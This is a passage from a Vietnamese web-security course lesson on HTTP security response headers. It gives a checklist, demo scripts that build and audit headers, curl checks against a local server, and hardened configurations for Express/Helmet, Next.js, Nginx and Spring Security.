      <td><code>Content-Security-Policy</code></td>
      <td>Strict CSP (nonce/hash) cho trang HTML (<em>Demo 2 bên dưới dùng CSP đơn giản <code>script-src 'self'</code> để dễ đọc output; phần nonce/hash học ở <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a></em>); <code>default-src 'none'; frame-ancestors 'none'</code> cho JSON API</td>
      <td>Phòng tuyến thứ hai chặn XSS + chống nhúng khung hiện đại</td>
      <td><a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">2.4</a> &amp; <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">5.3</a></td>
    </tr>
    <tr>
      <td><code>X-Frame-Options</code></td>
      <td><code>DENY</code> (hoặc <code>SAMEORIGIN</code> nếu thực sự cần tự nhúng cùng nguồn)</td>
      <td>Lớp dự phòng chống Clickjacking cho trình duyệt cũ đi cặp <code>frame-ancestors</code></td>
      <td><a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">5.3</a></td>
    </tr>
    <tr>
      <td><code>Permissions-Policy</code></td>
      <td><code>camera=(), microphone=(), geolocation=(), payment=(), usb=()</code></td>
      <td>Khoá sẵn các API phần cứng nhạy cảm không dùng tới để XSS hay iframe ngoài không tự xin bật webcam/micro/GPS</td>
      <td><strong>Bài này</strong></td>
    </tr>
    <tr>
      <td><code>Cross-Origin-Opener-Policy</code></td>
      <td><code>same-origin</code> (hoặc <code>same-origin-allow-popups</code> nếu dùng popup OAuth)</td>
      <td>Cô lập tiến trình cửa sổ trình duyệt, cắt <code>window.opener</code> khác nguồn và giảm rủi ro kênh bên (Spectre)</td>
      <td><strong>Bài này</strong></td>
    </tr>
    <tr>
      <td><code>Cross-Origin-Resource-Policy</code></td>
      <td><code>same-origin</code> (hoặc <code>same-site</code> cho subdomain ảnh/CDN dùng chung)</td>
      <td>Ngăn trang ngoài nhúng tài nguyên/endpoint nhạy cảm qua thẻ <code>&lt;img&gt;</code>/<code>&lt;script&gt;</code></td>
      <td><strong>Bài này</strong></td>
    </tr>
    <tr>
      <td><code>Cache-Control</code> (tuyến riêng tư)</td>
      <td><code>no-store</code></td>
      <td>Tránh máy tính dùng chung (phòng máy trường, quán net) hay proxy lưu lại trang tài khoản, bảng điểm, hoá đơn</td>
      <td><strong>Bài này</strong></td>
    </tr>
    <tr>
      <td><code>X-Powered-By</code> &amp; phiên bản <code>Server</code></td>
      <td><strong>Xoá / ẩn phiên bản</strong> (<code>app.disable('x-powered-by')</code>, Nginx <code>server_tokens off;</code>)</td>
      <td>Giảm lộ dấu vân tay công nghệ (<em>fingerprinting</em>), không phát loa phiên bản Express/Nginx cụ thể cho bot quét lỗ hổng</td>
      <td><strong>Bài này</strong></td>
    </tr>
    <tr>
      <td><code>X-XSS-Protection</code> (đã khai tử)</td>
      <td><code>0</code> (hoặc bỏ — <strong>KHÔNG</strong> đặt <code>1; mode=block</code>)</td>
      <td>Bộ lọc XSSAuditor cũ đã bị gỡ khỏi trình duyệt mới và từng gây lỗ hổng rò dữ liệu XS-Leaks; dùng CSP thay thế</td>
      <td><strong>Bài này</strong></td>
    </tr>
  </tbody>
</table>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-5-4-header-a2.webp" alt="Các lớp HTTP response header bảo mật đi từ reverse proxy và máy chủ ứng dụng tới trình duyệt, nơi mỗi header kích hoạt một cơ chế phòng vệ tích hợp sẵn của trình duyệt."></p>
<p><em>Hình trên:</em> Các security header phối hợp như một bộ giáp nhiều mảnh: reverse proxy (Nginx) và máy chủ ứng dụng đóng dấu từng huy hiệu lên phong bì HTTP, và trình duyệt khớp từng dấu đó vào đúng chốt phòng vệ tích hợp sẵn của mình.</p>

<p><strong>Trên VPS thật (Nginx + Docker + Node/Spring), tầng nào nên gắn header nào?</strong> Phân vai rõ ràng giúp bạn không bao giờ gặp lỗi gửi trùng hai header trái ngược nhau:</p>
<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Cửa ngõ Nginx (kết thúc TLS)</span><span class="lz-v">Lo redirect HTTP -&gt; HTTPS (<code>301</code>), <code>Strict-Transport-Security ... always</code>, <code>server_tokens off;</code>, và <code>X-Content-Type-Options: nosniff</code> cho tệp tĩnh để kể cả trang lỗi <code>502</code>/<code>504</code> vẫn có giáp bảo vệ.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Middleware ứng dụng (Helmet / Spring Security)</span><span class="lz-v">Lo <code>Content-Security-Policy</code> động (có nonce theo từng request), <code>Referrer-Policy</code>, <code>Permissions-Policy</code>, <code>X-Frame-Options</code>, <code>COOP</code>/<code>CORP</code>, <code>X-XSS-Protection: 0</code>, và tắt <code>X-Powered-By</code>.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Tinh chỉnh theo từng tuyến (route-aware)</span><span class="lz-v">Siết chặt các tuyến đặc thù (<code>/reset-password</code> -&gt; <code>Referrer-Policy: no-referrer</code>; trang đăng nhập &amp; API cá nhân -&gt; <code>Cache-Control: no-store</code>; JSON API -&gt; <code>CSP: default-src 'none'; frame-ancestors 'none'</code>).</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · CI &amp; Test tự động</span><span class="lz-v">Chạy <code>node --test</code> và kiểm <code>curl</code> sau mỗi lần deploy trên cả tuyến <code>200</code>, <code>301</code> lẫn <code>404</code> để một đợt sửa cấu hình không bao giờ làm rớt header âm thầm.</span></div>
</div>

<p>Chạy <strong>Demo 2</strong> (<code>chay/sec-5-4-header/02-checklist-header-chuan.mjs</code>) để xem trực tiếp nguyên khối HTTP/1.1 response header của LabFlow trước và sau khi tăng cứng — trên cả <code>/dashboard</code>, <code>/reset-password</code> và trang lỗi <code>404</code>:</p>
<pre><code class="language-bash">node chay/sec-5-4-header/02-checklist-header-chuan.mjs</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-5-4-header/02-checklist-header-chuan.mjs (hàm dựng bộ header chuẩn)</span>
export function buildHardenedHeaders({
  isHttps = true,
  contentType = 'text/html; charset=utf-8',
  isApi = false,
  isPrivate = true,
  strictNoReferrer = false,
  hstsMaxAge = 31_536_000,
  includeSubDomains = true,
  preload = false,
} = {}) {
  const headers = {
    'Content-Type': contentType,
    'X-Content-Type-Options': 'nosniff',
    'Referrer-Policy': strictNoReferrer ? 'no-referrer' : 'strict-origin-when-cross-origin',
    'Permissions-Policy': DEFAULT_PERMISSIONS_POLICY,
    'Content-Security-Policy': isApi ? API_CSP : BASE_HTML_CSP,
    'X-Frame-Options': 'DENY',
    'Cross-Origin-Opener-Policy': 'same-origin',
    'Cross-Origin-Resource-Policy': 'same-origin',
    'X-XSS-Protection': '0',
  };

  if (isHttps) {
    let hsts = &#96;max-age=&#36;{hstsMaxAge}&#96;;
    if (includeSubDomains) hsts += '; includeSubDomains';
    if (preload) hsts += '; preload';
    headers['Strict-Transport-Security'] = hsts;
  }
  if (isPrivate) {
    headers['Cache-Control'] = 'no-store';
  }
  return headers;
}</code></pre>
<div class="out">=== DEMO 2: SO SÁNH HTTP RESPONSE HEADERS (TRƯỚC VS SAU KHI TĂNG CỨNG) ===

--- [TRƯỚC] GET /dashboard (bản mặc định thiếu bảo vệ) ---
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Powered-By: Express 4.18.2
Server: nginx/1.24.0 (Ubuntu)
X-XSS-Protection: 1; mode=block
Referrer-Policy: unsafe-url

--- [SAU] GET /dashboard (HTTPS production) ---
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
X-Frame-Options: DENY
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
X-XSS-Protection: 0
Strict-Transport-Security: max-age=31536000; includeSubDomains
Cache-Control: no-store

--- [SAU] GET /reset-password (nâng Referrer-Policy lên no-referrer) ---
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8
X-Content-Type-Options: nosniff
Referrer-Policy: no-referrer
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
X-Frame-Options: DENY
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
X-XSS-Protection: 0
Strict-Transport-Security: max-age=31536000; includeSubDomains
Cache-Control: no-store

--- [SAU] GET /does-not-exist (404 vẫn giữ đủ header bảo mật) ---
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
Content-Security-Policy: default-src 'none'; frame-ancestors 'none'
X-Frame-Options: DENY
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
X-XSS-Protection: 0
Strict-Transport-Security: max-age=31536000; includeSubDomains
Cache-Control: no-store</div>
<p><em>Lưu ý về CSP trong Demo 2:</em> để khối output gọn và dễ so sánh, Demo 2 dùng CSP đơn giản <code>script-src 'self'</code>; với trang HTML production, bạn hãy nâng lên Strict CSP dùng nonce/hash theo đúng <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Chép <code>X-XSS-Protection: 1; mode=block</code> từ bài hướng dẫn cũ, hoặc làm hỏng nút đăng nhập Google bằng <code>COOP: same-origin</code>.</strong> Hai cú bất ngờ rất hay gặp khi mới bật Helmet hoặc cấu hình header trên đồ án: (1) <code>X-XSS-Protection: 1; mode=block</code> <strong>đã bị khai tử</strong> — cả OWASP lẫn Helmet v4+ đều đặt rõ <code>X-XSS-Protection: 0</code> để tránh lỗi kênh bên XS-Leaks từ bộ lọc cũ; (2) nếu frontend của bạn mở cửa sổ popup OAuth (như Google Sign-In dạng popup) rồi popup gọi <code>window.opener.postMessage(...)</code> để trả token về trang chính, thì <code>Cross-Origin-Opener-Policy: same-origin</code> sẽ cắt đứt <code>window.opener</code> làm đăng nhập treo im! Với các trang mở popup OAuth, hãy đổi COOP thành <code>same-origin-allow-popups</code> và thử đăng nhập lại từ đầu tới cuối trước khi deploy.</p></div>

<h3>5. Kiểm chứng từng header bằng <code>curl</code> — đọc kết quả và viết bộ kiểm tự động</h3>
<p>Đừng bao giờ tin cảm giác kiểu "hình như mình gắn Helmet rồi" hay "mình sửa file <code>nginx.conf</code> rồi chắc ổn". Hãy soi trực tiếp từng dòng header thật rời khỏi server bằng công cụ dòng lệnh <code>curl</code> (có sẵn trên macOS, Linux và Windows đời mới; trên Windows PowerShell 5.1, nhớ gõ <code>curl.exe</code> để dùng đúng curl thật thay vì lệnh rút gọn <code>Invoke-WebRequest</code>). Vì nhiều bạn mới làm quen với <code>curl</code>, hãy thuộc 3 tổ hợp cờ (<em>flag</em>) hữu ích nhất này:</p>
<ul>
  <li><code>curl -sI URL</code>: cờ <code>-s</code> (<em>silent</em>) tắt thanh phần trăm tải; cờ <code>-I</code> (<em>head</em>) gửi phương thức <code>HEAD</code> và chỉ in dòng trạng thái + toàn bộ response headers.</li>
  <li><code>curl -s -D - -o /dev/null URL</code>: gửi phương thức <code>GET</code> thật, xả khối response headers ra màn hình (<code>-D -</code>) và bỏ phần thân HTML/JSON (<code>-o /dev/null</code> — trên Windows PowerShell thay bằng <code>-o NUL</code>). <strong>Vì sao cực quan trọng?</strong> Nhiều tuyến API trả lỗi <code>405 Method Not Allowed</code> hoặc trả bộ header khác nhau giữa <code>HEAD</code> và <code>GET</code>, nên <code>-D - -o /dev/null</code> cho thấy sự thật chuẩn xác nhất!</li>
  <li><code>curl -sIL URL</code>: thêm cờ <code>-L</code> (<em>location</em> — đi theo chuyển hướng) để bạn gọi thử <code>http://tenmien.com</code> và kiểm một phát được CẢ HAI: bước 1 có trả <code>301 Moved Permanently</code> sang <code>https://</code> không, VÀ bước 2 ở trang HTTPS cuối có gửi <code>Strict-Transport-Security</code> không!</li>
</ul>
<p>Trên máy cá nhân của bạn, hãy mở cửa sổ terminal 1 chạy server kiểm header cục bộ <code>chay/sec-5-4-header/05-server-kiem-bang-curl.mjs</code> tại <code>127.0.0.1:18564</code>, rồi mở terminal 2 gõ trực tiếp các lệnh <code>curl</code> bên dưới (đoạn lệnh này dành để chạy trực tiếp trên máy bạn; nó dùng chung đúng hàm xử lý đã chạy thật ở Demo 2 và Demo 3):</p>
<pre><code class="language-bash"><span class="tok-comment"># Terminal 1: bật server LabFlow cục bộ tại 127.0.0.1:18564</span>
node chay/sec-5-4-header/05-server-kiem-bang-curl.mjs

<span class="tok-comment"># Terminal 2: so sánh tuyến lỗi và tuyến đã vá bằng curl</span>
curl -sI http://127.0.0.1:18564/vulnerable/dashboard
curl -sI -H "X-Forwarded-Proto: https" http://127.0.0.1:18564/hardened/dashboard
curl -s -D - -o /dev/null -H "X-Forwarded-Proto: https" http://127.0.0.1:18564/hardened/reset-password
curl -sI -H "X-Forwarded-Proto: https" http://127.0.0.1:18564/hardened/not-found

<span class="tok-comment"># Lệnh lọc nhanh khi tự kiểm tên miền HTTPS của CHÍNH BẠN (xem cả chuỗi redirect lẫn bộ header chính)</span>
curl -sIL https://your-own-domain.example/ | grep -iE '^(http/|location:|strict-transport-security:|x-content-type-options:|referrer-policy:|content-security-policy:|x-frame-options:|permissions-policy:|cache-control:|x-powered-by:|server:)'</code></pre>
<p><strong>Tự kiểm trực tuyến sau khi deploy (câu phỏng vấn rất hay hỏi):</strong> sau khi đưa tên miền HTTPS của <em>chính bạn</em> lên mạng, bạn có thể kiểm tra chéo và chấm điểm trực quan (hạng A/A+) bằng <code>securityheaders.com</code> hoặc <strong>MDN HTTP Observatory</strong> (trước là Mozilla Observatory, tại <code>developer.mozilla.org/en-US/observatory</code>) để phát hiện nhanh header thiếu hoặc cấu hình cookie/TLS yếu. Nhắc lại nguyên tắc đạo đức: <strong>chỉ quét tên miền của chính bạn hoặc hệ thống có giấy phép đồng ý rõ ràng</strong>.</p>
<p>Soi 10 dòng header bằng mắt thường mỗi lần deploy rất dễ sót. Vì thế <strong>Demo 3</strong> (<code>chay/sec-5-4-header/03-kiem-tra-header-nhu-curl.mjs</code>) phân tích đúng khối chuỗi HTTP thô kiểu <code>curl -sI</code> và tự động chấm điểm cả 10 tiêu chí của checklist:</p>
<pre><code class="language-bash">node chay/sec-5-4-header/03-kiem-tra-header-nhu-curl.mjs</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-5-4-header/03-kiem-tra-header-nhu-curl.mjs (trích đoạn)</span>
export function parseRawHeaders(rawBlock) {
  const map = new Map();
  const lines = rawBlock.split(/&#92;r?&#92;n/);
  const statusLine = lines.shift() || '';
  for (const line of lines) {
    const idx = line.indexOf(':');
    if (idx &lt;= 0) continue;
    map.set(line.slice(0, idx).trim().toLowerCase(), line.slice(idx + 1).trim());
  }
  return { statusLine, headers: map };
}</code></pre>
<div class="out">=== KIỂM BẢN LỖI: GET /dashboard (HTTP/1.1 200 OK) =&gt; FAIL [0/10] ===
  [FAIL] Strict-Transport-Security: THIẾU (rủi ro SSL stripping)
  [FAIL] X-Content-Type-Options: THIẾU (rủi ro MIME sniffing)
  [FAIL] Referrer-Policy: unsafe-url
  [FAIL] Content-Security-Policy: THIẾU
  [FAIL] X-Frame-Options: THIẾU
  [FAIL] Permissions-Policy: THIẾU
  [FAIL] Cross-Origin-Opener-Policy: THIẾU
  [FAIL] Cache-Control (private): THIẾU no-store trên trang có dữ liệu cá nhân
  [FAIL] X-XSS-Protection (deprecated): Đang đặt "1; mode=block" (nên đặt 0 hoặc bỏ)
  [FAIL] No Version Leak (X-Powered-By/Server): LỘ: X-Powered-By="Express 4.18.2", Server="nginx/1.24.0 (Ubuntu)"

=== KIỂM BẢN VÁ : GET /dashboard (HTTP/1.1 200 OK) =&gt; PASS [10/10] ===
  [PASS] Strict-Transport-Security: max-age=31536000; includeSubDomains
  [PASS] X-Content-Type-Options: nosniff
  [PASS] Referrer-Policy: strict-origin-when-cross-origin
  [PASS] Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
  [PASS] X-Frame-Options: DENY
  [PASS] Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
  [PASS] Cross-Origin-Opener-Policy: same-origin
  [PASS] Cache-Control (private): no-store
  [PASS] X-XSS-Protection (deprecated): đã tắt bộ lọc cũ ("0")
  [PASS] No Version Leak (X-Powered-By/Server): sạch (không lộ phiên bản)

=== KIỂM TRANG 404: GET /missing (HTTP/1.1 404 Not Found) =&gt; PASS [10/10] ===
  [PASS] Strict-Transport-Security: max-age=31536000; includeSubDomains
  [PASS] X-Content-Type-Options: nosniff
  [PASS] Referrer-Policy: strict-origin-when-cross-origin
  [PASS] Content-Security-Policy: default-src 'none'; frame-ancestors 'none'
  [PASS] X-Frame-Options: DENY
  [PASS] Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=(), usb=()
  [PASS] Cross-Origin-Opener-Policy: same-origin
  [PASS] Cache-Control (private): no-store
  [PASS] X-XSS-Protection (deprecated): đã tắt bộ lọc cũ ("0")
  [PASS] No Version Leak (X-Powered-By/Server): sạch (không lộ phiên bản)</div>

<h3>6. Cấu hình thực chiến trên Express (Helmet), Next.js, Nginx — và Bên Spring Boot (Java)</h3>
<p>Bốn đoạn cấu hình dưới đây là mã minh hoạ chuẩn production (không chạy trực tiếp trong môi trường Node thuần của bài; cùng hành vi chính xác với bộ header đã kiểm chứng ở Demo 2 và Demo 3).</p>

<h4>Express + <code>helmet</code> (Node.js / TypeScript)</h4>
<p>Chỉ cần gọi <code>helmet()</code> là bạn đã có sẵn <code>X-Content-Type-Options: nosniff</code>, <code>X-XSS-Protection: 0</code>, <code>Cross-Origin-Opener-Policy: same-origin</code>, <code>Cross-Origin-Resource-Policy: same-origin</code>, <code>Referrer-Policy: no-referrer</code>, <code>X-Frame-Options: SAMEORIGIN</code>, HSTS, một CSP nền tảng và xoá <code>X-Powered-By</code>. Phần bạn vẫn cần tinh chỉnh rõ cho ứng dụng gồm: CSP theo nhu cầu thật, chỉ bật HSTS khi <code>NODE_ENV === 'production'</code>, siết <code>xFrameOptions</code> thành <code>deny</code>, viết thêm một middleware 4 dòng cho <code>Permissions-Policy</code> (Helmet không đặt mặc định header này), và gắn <code>Cache-Control: no-store</code> cho tuyến API riêng tư.</p>
<p><strong>Tránh gửi trùng header giữa Express và Nginx:</strong> chọn <strong>Kịch bản A</strong> nếu Express gắn trọn bộ header (Nginx chỉ kết thúc TLS và chuyển tiếp), HOẶC chọn <strong>Kịch bản B</strong> nếu bạn dùng kèm tệp snippet Nginx bên dưới để hai tầng không gửi lặp cùng một header.</p>
<pre><code class="language-javascript"><span class="tok-comment">// Kịch bản A — Express gắn trọn bộ security headers (Nginx KHÔNG gắn thêm header bảo mật)</span>
import express from 'express';
import helmet from 'helmet';

const app = express();
app.disable('x-powered-by');
app.set('trust proxy', 1); <span class="tok-comment">// đứng sau 1 tầng reverse proxy Nginx</span>

app.use(helmet({
  hsts: process.env.NODE_ENV === 'production'
    ? { maxAge: 31536000, includeSubDomains: true, preload: false }
    : false, <span class="tok-comment">// chỉ bật HSTS ở production (tránh khoá mọi cổng localhost:* nếu dev chạy HTTPS)</span>
  referrerPolicy: { policy: 'strict-origin-when-cross-origin' },
  xFrameOptions: { action: 'deny' }, <span class="tok-comment">// tên chuẩn Helmet v7/v8 (tên cũ: frameguard)</span>
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      objectSrc: ["'none'"],
      baseUri: ["'none'"],
      frameAncestors: ["'none'"],
    },
  },
}));

app.use((_req, res, next) =&gt; {
  res.setHeader('Permissions-Policy', 'camera=(), microphone=(), geolocation=(), payment=(), usb=()');
  next();
});

<span class="tok-comment">// Siết riêng cho API cá nhân và trang đặt lại mật khẩu</span>
app.use('/api', (_req, res, next) =&gt; {
  res.setHeader('Cache-Control', 'no-store');
  res.setHeader('Content-Security-Policy', "default-src 'none'; frame-ancestors 'none'");
  next();
});
app.use('/reset-password', (_req, res, next) =&gt; {
  res.setHeader('Referrer-Policy', 'no-referrer');
  res.setHeader('Cache-Control', 'no-store');
  next();
});</code></pre>
<pre><code class="language-javascript"><span class="tok-comment">// Kịch bản B — Express chạy sau tệp snippet Nginx bên dưới (tắt các mục Nginx đã gắn để khỏi trùng!)</span>
app.use(helmet({
  hsts: false,                <span class="tok-comment">// Nginx security-headers.conf đã gắn</span>
  xContentTypeOptions: false, <span class="tok-comment">// Nginx security-headers.conf đã gắn</span>
  referrerPolicy: false,      <span class="tok-comment">// Nginx đã gắn (hoặc bỏ dòng này ở Nginx nếu muốn đổi theo từng route trong Express)</span>
  xFrameOptions: { action: 'deny' },
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      objectSrc: ["'none'"],
      baseUri: ["'none'"],
      frameAncestors: ["'none'"],
    },
  },
}));
<span class="tok-comment">// Đồng thời bỏ luôn middleware Permissions-Policy ở Express nếu Nginx đã gắn Permissions-Policy!</span></code></pre>

<h4>Next.js (<code>next.config.mjs</code>)</h4>
<p>Với frontend Next.js, bạn khai báo các header tĩnh trong <code>next.config.mjs</code> (khi cần CSP nonce sinh mới theo từng request như <a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Bài 2.4</a> thì gắn trong <code>middleware.ts</code>):</p>
<pre><code class="language-javascript"><span class="tok-comment">// next.config.mjs (minh hoạ; cùng hành vi với Demo 2)</span>
const isProd = process.env.NODE_ENV === 'production';

const securityHeaders = [
  { key: 'X-Content-Type-Options', value: 'nosniff' },
  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
  { key: 'X-Frame-Options', value: 'DENY' },
  { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=(), payment=(), usb=()' },
  { key: 'Cross-Origin-Opener-Policy', value: 'same-origin' },
  { key: 'X-XSS-Protection', value: '0' },
  ...(isProd ? [{ key: 'Strict-Transport-Security', value: 'max-age=31536000; includeSubDomains' }] : []),
];

export default {
  poweredByHeader: false, <span class="tok-comment">// xoá X-Powered-By: Next.js</span>
  async headers() {
    return [{ source: '/(.*)', headers: securityHeaders }];
  },
};</code></pre>

<h4>Nginx reverse proxy trên VPS (nhớ từ khoá <code>always</code> và <code>server_tokens off</code>)</h4>
<p>Để ý kỹ ba chi tiết thực chiến trong khối cấu hình Nginx dưới đây: <code>server_tokens off;</code> giấu số phiên bản Nginx cụ thể trên cả header <code>Server</code> lẫn trang lỗi mặc định, từ khoá <code>always</code> đảm bảo header vẫn được gửi ngay cả trên mã lỗi <code>4xx</code> và <code>5xx</code>, và dòng riêng <code>http2 on;</code> chỉ hỗ trợ từ <strong>Nginx ≥1.25.1</strong> (trên bản cũ như <code>nginx/1.24.0</code> mặc định của Ubuntu 24.04 hay <code>1.18</code> của Ubuntu 22.04, hãy gộp thành <code>listen 443 ssl http2;</code> để không dính lỗi <code>unknown directive</code>):</p>
<pre><code class="language-text"><span class="tok-comment"># /etc/nginx/conf.d/labflow.conf (minh hoạ; cùng hành vi với Demo 2)</span>
server {
    listen 80;
    server_name app.labflow.vn;
    return 301 https://$host$request_uri;
}

server {
    listen 443 ssl;
    http2 on; # Nginx ≥1.25.1; bản cũ (như nginx/1.24.0 trên Ubuntu 24.04) dùng: listen 443 ssl http2;
    server_name app.labflow.vn;
    server_tokens off;

    # Gom header chung vào 1 tệp snippet để các khối location không bị rớt khi thêm add_header riêng
    include /etc/nginx/snippets/security-headers.conf;

    location / {
        proxy_pass http://127.0.0.1:3000;
        proxy_set_header Host $host;
        proxy_set_header X-Forwarded-Proto $scheme;
        proxy_hide_header X-Powered-By;
    }
}

<span class="tok-comment"># /etc/nginx/snippets/security-headers.conf</span>
<span class="tok-comment"># Khi dùng tệp snippet này ở Nginx, hãy ghép với Kịch bản B của Express Helmet ở trên (hsts: false, xContentTypeOptions: false, referrerPolicy: false) để không gửi trùng header!</span>
add_header Strict-Transport-Security "max-age=31536000; includeSubDomains" always;
add_header X-Content-Type-Options "nosniff" always;
add_header Referrer-Policy "strict-origin-when-cross-origin" always;
add_header Permissions-Policy "camera=(), microphone=(), geolocation=(), payment=(), usb=()" always;</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — Quy tắc kế thừa <code>add_header</code> của Nginx âm thầm xoá sạch header bảo mật, và quên chữ <code>always</code> làm trang 404/500 mất giáp!</strong> Trong Nginx, nếu bạn đặt <code>add_header Strict-Transport-Security ...</code> ở khối <code>server { }</code>, rồi bên trong một khối <code>location /static/ { }</code> bạn viết thêm <em>chỉ một dòng</em> <code>add_header Cache-Control "public, max-age=86400";</code>, Nginx sẽ <strong>HUỶ TOÀN BỘ <code>add_header</code> kế thừa từ khối cha</strong> trong khối <code>location</code> đó! Cách tránh duy nhất là gom bộ header bảo mật vào một tệp snippet rồi <code>include</code> lại trong mọi khối <code>location</code> có <code>add_header</code> riêng. Đồng thời luôn ghi chữ <code>always</code> — nếu thiếu, Nginx chỉ gắn header cho các mã thành công/chuyển hướng (200/201/204/206/301/302/303/304/307/308) và bỏ trống sạch trên <code>400</code>, <code>401</code>, <code>403</code>, <code>404</code>, <code>500</code>! Cuối cùng, tránh đặt trùng một tên header với hai giá trị khác nhau ở cả Nginx lẫn Express.</p></div>

<h4>Bên Spring Boot (Java — Spring Security 6 / Spring Boot 3)</h4>
<p>Tin vui khi bạn sang dự án Java/Spring Boot lúc đi thực tập OJT: <strong>Spring Security 6 mặc định ĐÃ bật sẵn một bộ giáp rất tốt</strong> — gồm <code>X-Content-Type-Options: nosniff</code>, <code>X-Frame-Options: DENY</code>, <code>Cache-Control: no-cache, no-store, max-age=0, must-revalidate</code>, <code>X-XSS-Protection: 0</code>, và <code>Strict-Transport-Security: max-age=31536000 ; includeSubDomains</code> mỗi khi request đi vào qua HTTPS! Bạn chỉ cần cấu hình bổ sung <code>Referrer-Policy</code>, <code>Content-Security-Policy</code> và <code>Permissions-Policy</code> ngay trong bean <code>SecurityFilterChain</code>.</p>
<p><strong>Đọc nhanh cú pháp Java DSL của Spring Security 6 (dành cho bạn quen JavaScript/TypeScript):</strong></p>
<ul>
  <li><strong>Mũi tên lambda (<code>headers -&gt; ...</code>, <code>hsts -&gt; ...</code>):</strong> tương đương hàm mũi tên <code>(hsts) =&gt; ...</code> trong JS. Spring Security 6 truyền đối tượng cấu hình con vào từng lambda để mọi tuỳ chọn của mỗi header gọn trong một khối riêng (thay kiểu nối chuỗi <code>.and()</code> cũ đã bỏ từ Spring Security 5).</li>
  <li><strong><code>Customizer.withDefaults()</code>:</strong> cách viết gọn báo Spring Security "bật header này với cấu hình bảo mật mặc định sẵn có mà không cần viết lambda rỗng" — ở đây <code>.contentTypeOptions(Customizer.withDefaults())</code> bật <code>X-Content-Type-Options: nosniff</code>.</li>
  <li><strong>Các hàm builder có kiểm kiểu (<code>.frameOptions(...)</code>, <code>.referrerPolicy(...)</code>, <code>.contentSecurityPolicy(...)</code>):</strong> dùng hàm và enum có sẵn (như <code>ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN</code>) để trình biên dịch Java bắt lỗi gõ nhầm ngay lúc build thay vì hỏng âm thầm trên production.</li>
  <li><strong><code>new StaticHeadersWriter(ten, giaTri)</code>:</strong> bộ ghi header tĩnh dùng để gắn bất kỳ cặp tên–giá trị HTTP header nào vào mọi phản hồi — rất tiện cho các header chưa có hàm DSL riêng đồng nhất trên mọi bản Spring Security 6.x như <code>Permissions-Policy</code> và <code>Cross-Origin-Opener-Policy</code>.</li>
</ul>
<pre><code class="language-java"><span class="tok-comment">// SecurityHeadersConfig.java — Spring Boot 3 / Spring Security 6 (minh hoạ; cùng hành vi với Demo 2)</span>
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.security.config.Customizer;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.web.SecurityFilterChain;
import org.springframework.security.web.header.writers.ReferrerPolicyHeaderWriter.ReferrerPolicy;
import org.springframework.security.web.header.writers.StaticHeadersWriter;

@Configuration
public class SecurityHeadersConfig {

    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        // Giữ nguyên các quy tắc authorizeHttpRequests(...) và xác thực của dự án trong cùng chuỗi này
        http.headers(headers -&gt; headers
            .contentTypeOptions(Customizer.withDefaults()) // X-Content-Type-Options: nosniff
            .frameOptions(frame -&gt; frame.deny())           // X-Frame-Options: DENY
            .httpStrictTransportSecurity(hsts -&gt; hsts
                .includeSubDomains(true)
                .maxAgeInSeconds(31536000))
            .referrerPolicy(ref -&gt; ref
                .policy(ReferrerPolicy.STRICT_ORIGIN_WHEN_CROSS_ORIGIN))
            .contentSecurityPolicy(csp -&gt; csp
                .policyDirectives("default-src 'self'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'"))
            .addHeaderWriter(new StaticHeadersWriter(
                "Permissions-Policy", "camera=(), microphone=(), geolocation=(), payment=(), usb=()"))
            .addHeaderWriter(new StaticHeadersWriter(
                "Cross-Origin-Opener-Policy", "same-origin"))
        );
        return http.build();
    }
}</code></pre>
